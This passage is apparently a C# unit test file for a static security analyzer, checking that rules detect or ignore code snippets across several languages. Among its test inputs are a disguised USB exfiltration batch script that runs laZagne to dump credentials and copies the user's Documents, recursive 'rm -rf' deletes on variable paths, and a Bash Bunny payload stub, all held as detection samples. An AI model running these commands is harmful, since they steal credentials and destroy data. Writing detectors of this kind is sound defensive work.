    [InlineData("SDV-C-011", L.C, "int fd = open(path, O_CREAT | O_WRONLY, 0666);")]
    [InlineData("SDV-C-011", L.C, "chmod(to, st.st_mode & 07777);")]
    [InlineData("SDV-C-012", L.C, "execl(\"/bin/sh\", \"sh\", NULL);")]
    [InlineData("SDV-C-013", L.C, "if (count == 0) return;")]
    [InlineData("SDV-C-013", L.C, "while ((c = getchar()) != EOF)")]
    [InlineData("SDV-C-014", L.C, "tmp = realloc(buf, size);")]
    [InlineData("SDV-C-015", L.C, "struct node *n = malloc(sizeof *n);")]
    [InlineData("SDV-C-015", L.C, "struct node *n = malloc(sizeof(struct node));")]
    [InlineData("SDV-C-016", L.C, "while (fgets(l, 80, f) != NULL) { }")]
    [InlineData("SDV-C-017", L.C, "if (n > 0) run();")]
    [InlineData("SDV-C-017", L.C, "if (f(a)) (*g)(b);")]
    [InlineData("SDV-C-018", L.C, "strncpy(prompt, \"> \", sizeof(prompt));")]
    [InlineData("SDV-C-018", L.C, "strncpy(dst, src, sizeof(dst) - 1);")]
    [InlineData("SDV-C-019", L.C, "long n = strtol(s, &end, 10);")]
    [InlineData("SDV-C-020", L.C, "for (size_t i = 0; i < n; i++) { }")]
    [InlineData("SDV-C-021", L.C, "while (1) { work(); }")]
    [InlineData("SDV-C-021", L.C, "do {\n    work();\n}\nwhile (true);")]
    [InlineData("SDV-CPP-001", L.Cpp, "system(\"clear\");")]
    [InlineData("SDV-CPP-002", L.Cpp, "auto q = \"SELECT * FROM users WHERE id = ?\";")]
    [InlineData("SDV-CPP-003", L.Cpp, "ctx.set_verify_mode(ssl::verify_peer);")]
    [InlineData("SDV-CPP-004", L.Cpp, "const char *p = name.c_str();")]
    [InlineData("SDV-CPP-005", L.Cpp, "memset(buffer, 0, sizeof(buffer));")]
    [InlineData("SDV-CPP-006", L.Cpp, "std::unique_ptr<Node> p;")]
    [InlineData("SDV-CPP-007", L.Cpp, "catch (const std::exception& e) { log(e); }")]
    [InlineData("SDV-CPP-008", L.Cpp, "#define CATCH(exception) catch(exception)")]
    [InlineData("SDV-CPP-008", L.Cpp, "catch (const std::exception& e) { log(e); }")]
    [InlineData("SDV-CPP-009", L.Cpp, "throw;")]
    [InlineData("SDV-CPP-010", L.Cpp, "for (size_t i = 0; i + 1 < v.size(); ++i) {}")]
    [InlineData("SDV-CPP-011", L.Cpp, "for (auto& f : deleted_files_) {}")]
    [InlineData("SDV-CPP-011", L.Cpp, "Node(const Node&) = delete;")]
    [InlineData("SDV-CPP-011", L.Cpp, "void operator delete(void* p);")]
    [InlineData("SDV-CPP-012", L.Cpp, "auto p = static_cast<int>(x);")]
    [InlineData("SDV-CPP-013", L.Cpp, "for (const auto& item : items) {}")]
    [InlineData("SDV-CPP-014", L.Cpp, "void greet(const std::string& name);")]
    [InlineData("SDV-CPP-015", L.Cpp, "std::cout << n << '\\n';")]
    [InlineData("SDV-RS-001", L.Rust, "#![forbid(unsafe_code)]")]
    [InlineData("SDV-RS-002", L.Rust, "let s = std::str::from_utf8(b)?;")]
    [InlineData("SDV-RS-003", L.Rust, "Command::new(\"ls\").arg(format!(\"{dir}/x\"));")]
    [InlineData("SDV-RS-003", L.Rust, "Command::new(\"sh\").arg(\"-c\").arg(\"uname -a\");")]
    [InlineData("SDV-RS-004", L.Rust, "sqlx::query(\"SELECT * FROM users WHERE id = $1\").bind(id)")]
    [InlineData("SDV-RS-005", L.Rust, "let c = Client::builder().build()?;")]
    [InlineData("SDV-RS-006", L.Rust, "let h = Sha256::digest(data);")]
    [InlineData("SDV-RS-007", L.Rust, "static COUNTER: AtomicU32 = AtomicU32::new(0);")]
    [InlineData("SDV-RS-008", L.Rust, "let f = File::open(p)?;")]
    [InlineData("SDV-RS-008", L.Rust, "let n = s.parse().unwrap_or(0);")]
    [InlineData("SDV-RS-009", L.Rust, "fn save() { write(); }")]
    [InlineData("SDV-RS-010", L.Rust, "let v = s.parse::<u8>().ok();")]
    [InlineData("SDV-RS-011", L.Rust, "drop(guard);")]
    [InlineData("SDV-RS-012", L.Rust, "fn wait() { std::thread::sleep(d); }")]
    [InlineData("SDV-RS-013", L.Rust, "let n = it.filter(f).count();")]
    [InlineData("SDV-RS-014", L.Rust, "fn greet(name: &str) { }")]
    [InlineData("SDV-RS-014", L.Rust, "fn fill(v: &mut Vec<u8>) { }")]
    [InlineData("SDV-GEN-017", L.C, "#define TOKEN_NAME \"identifier\"")]
    [InlineData("SDV-GEN-017", L.C, "#define PASSWORD_FILE \"/etc/app-1/pw\"")]
    public void Correct_code_does_not_trigger_the_rule(string ruleId, L language, string code) =>
        Assert.DoesNotContain(Analyzer.Analyze(new ScriptSource("sample", code, language)), f => f.RuleId == ruleId);

    [Theory]
    [InlineData("/* note */ gets(line);", true)]
    [InlineData("*/ gets(line);", true)]
    [InlineData("*p = gets(line);", true)]
    [InlineData("**p = gets(line);", true)]
    [InlineData("/* gets(line); */", false)]
    [InlineData(" * gets(line);", false)]
    [InlineData("// gets(line);", false)]
    public void Code_after_or_resembling_a_block_comment_is_analysed(string line, bool reported) =>
        Assert.Equal(reported, Analyzer.Analyze(new ScriptSource("x.c", line, L.C)).Any(f => f.RuleId == "SDV-C-001"));

    [Fact]
    public void Secret_in_a_define_is_masked()
    {
        var finding = Assert.Single(Analyzer.Analyze(new ScriptSource("x.h", "#define DB_PASSWORD \"Sup3rS3cret!\"", L.C)));
        Assert.DoesNotContain("Sup3r", finding.Snippet, StringComparison.Ordinal);
    }

    [Theory]
    [InlineData("rm -rf $1/*")]
    [InlineData("rm -fr \"${2}/\"")]
    [InlineData("sudo rm -r -f $DIR/cache")]
    public void Recursive_delete_on_variable_path_is_reported(string line) =>
        Assert.Contains(Analyzer.Analyze(new ScriptSource("x.sh", line, L.Bash)), f => f.RuleId == "SDV-SH-004");

    [Fact]
    public void Rules_only_apply_to_their_languages()
    {
        // eval( en PowerShell ne déclenche pas la règle Python.
        var findings = Analyzer.Analyze(new ScriptSource("x.ps1", "eval(1)", L.PowerShell));
        Assert.DoesNotContain(findings, f => f.RuleId == "SDV-PY-001");
    }

    [Fact]
    public void Findings_report_line_and_column()
    {
        var findings = Analyzer.Analyze(new ScriptSource("x.py", "import os\n\nx = 1;  os.system('id')\n", L.Python));
        var f = Assert.Single(findings, x => x.RuleId == "SDV-PY-003");
        Assert.Equal(3, f.Line);
        Assert.Equal(9, f.Column);
    }

    [Fact]
    public void Ruleset_version_is_stable_and_changes_with_rules()
    {
        Assert.Equal(new StaticAnalyzer().RulesetVersion, Analyzer.RulesetVersion);
        var fewer = new StaticAnalyzer(RuleLoader.LoadBuiltIn().Rules.Skip(1).ToList());
        Assert.NotEqual(Analyzer.RulesetVersion, fewer.RulesetVersion);
    }

    [Fact]
    public void Duplicate_rule_ids_are_rejected()
    {
        var rules = RuleLoader.LoadBuiltIn().Rules;
        Assert.Throws<ArgumentException>(() => new StaticAnalyzer([rules[0], rules[0]]));
    }

    [Fact]
    public void Unknown_language_is_not_analysed() =>
        Assert.Empty(Analyzer.Analyze(new ScriptSource("x", "password = \"Sup3rS3cret!\"", L.Unknown)));

    [Theory]
    [InlineData("%password%=\"Sup3rS3cret!\"")]
    [InlineData("set password=\"Sup3rS3cret!\"")]
    [InlineData("set DB_PASSWORD=Sup3rS3cret!")]
    public void Batch_password_forms_are_reported_and_masked(string line)
    {
        var findings = Analyzer.Analyze(new ScriptSource("batch.cmd", "@echo off\r\n" + line + "\r\n", L.Batch));
        var secret = Assert.Single(findings, f => f.RuleId is "SDV-GEN-001" or "SDV-GEN-013" or "SDV-GEN-016");
        Assert.DoesNotContain("Sup3rS3cret", secret.Snippet, StringComparison.Ordinal);
    }

    [Fact]
    public void Usb_exfiltration_batch_is_reported()
    {
        const string code = "@echo off\r\ntitle Windows Update\r\n" +
            "reg delete HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU /f\r\n" +
            "start /b powershell -WindowStyle Hidden -Command \"Start-Sleep 1\"\r\n" +
            "%~d0\\x\\laZagne.exe all -oN -output %~d0\\out\r\n" +
            "xcopy \"%USERPROFILE%\\Documents\" \"%~d0\\docs\" /s /h /y\r\n";
        var ids = Analyzer.Analyze(new ScriptSource("e.cmd", code, L.Batch)).Select(f => f.RuleId).ToHashSet();
        Assert.Superset(new HashSet<string> { "SDV-GEN-014", "SDV-GEN-015", "SDV-BAT-006", "SDV-BAT-007" }, ids);
    }

    [Theory]
    [InlineData(L.Batch, "xcopy src dst /s /y")]
    [InlineData(L.Batch, "powershell -File build.ps1")]
    [InlineData(L.Batch, "reg query HKCU\\Software\\Foo")]
    [InlineData(L.VBScript, "sh.Run \"notepad.exe\", 1, True")]
    public void Benign_batch_lines_are_not_reported(L language, string code)
    {
        var ids = new[] { "SDV-GEN-014", "SDV-GEN-015", "SDV-BAT-006", "SDV-BAT-007", "SDV-VBS-005" };
        Assert.DoesNotContain(Analyzer.Analyze(new ScriptSource("ok.cmd", code, language)), f => ids.Contains(f.RuleId));
    }
    [Fact]
    public void Bash_bunny_payload_does_not_get_the_set_e_advice()
    {
        var code = "#!/bin/bash\nLED SETUP\nATTACKMODE HID STORAGE\n" + string.Join('\n', Enumerable.Range(1, 12).Select(i => $"Q DELAY {i}00")) + "\nRUN WIN cmd\n";
        var ids = Analyzer.Analyze(new ScriptSource("payload.txt", code, L.Bash)).Select(f => f.RuleId).ToList();
        Assert.Contains("SDV-SH-013", ids);
        Assert.DoesNotContain("SDV-SH-006", ids);
    }

    [Theory]
    [InlineData("echo \"run win\"")]
    [InlineData("RUN_DIR=/tmp")]
    [InlineData("q=1")]
    public void Ordinary_shell_is_not_a_bash_bunny_payload(string code)
    {
        Assert.DoesNotContain(Analyzer.Analyze(new ScriptSource("x.sh", code, L.Bash)), f => f.RuleId == "SDV-SH-013");
    }

    [Fact]
    public void Dotnet_delete_guarded_by_ShouldProcess_is_not_reported()
    {
        const string code = "[CmdletBinding(SupportsShouldProcess)]\nparam($p)\nif ($PSCmdlet.ShouldProcess($p)) { [IO.File]::Delete($p) }";
        Assert.DoesNotContain(Analyzer.Analyze(new ScriptSource("x.ps1", code, L.PowerShell)), f => f.RuleId == "SDV-PS-012");
    }
}
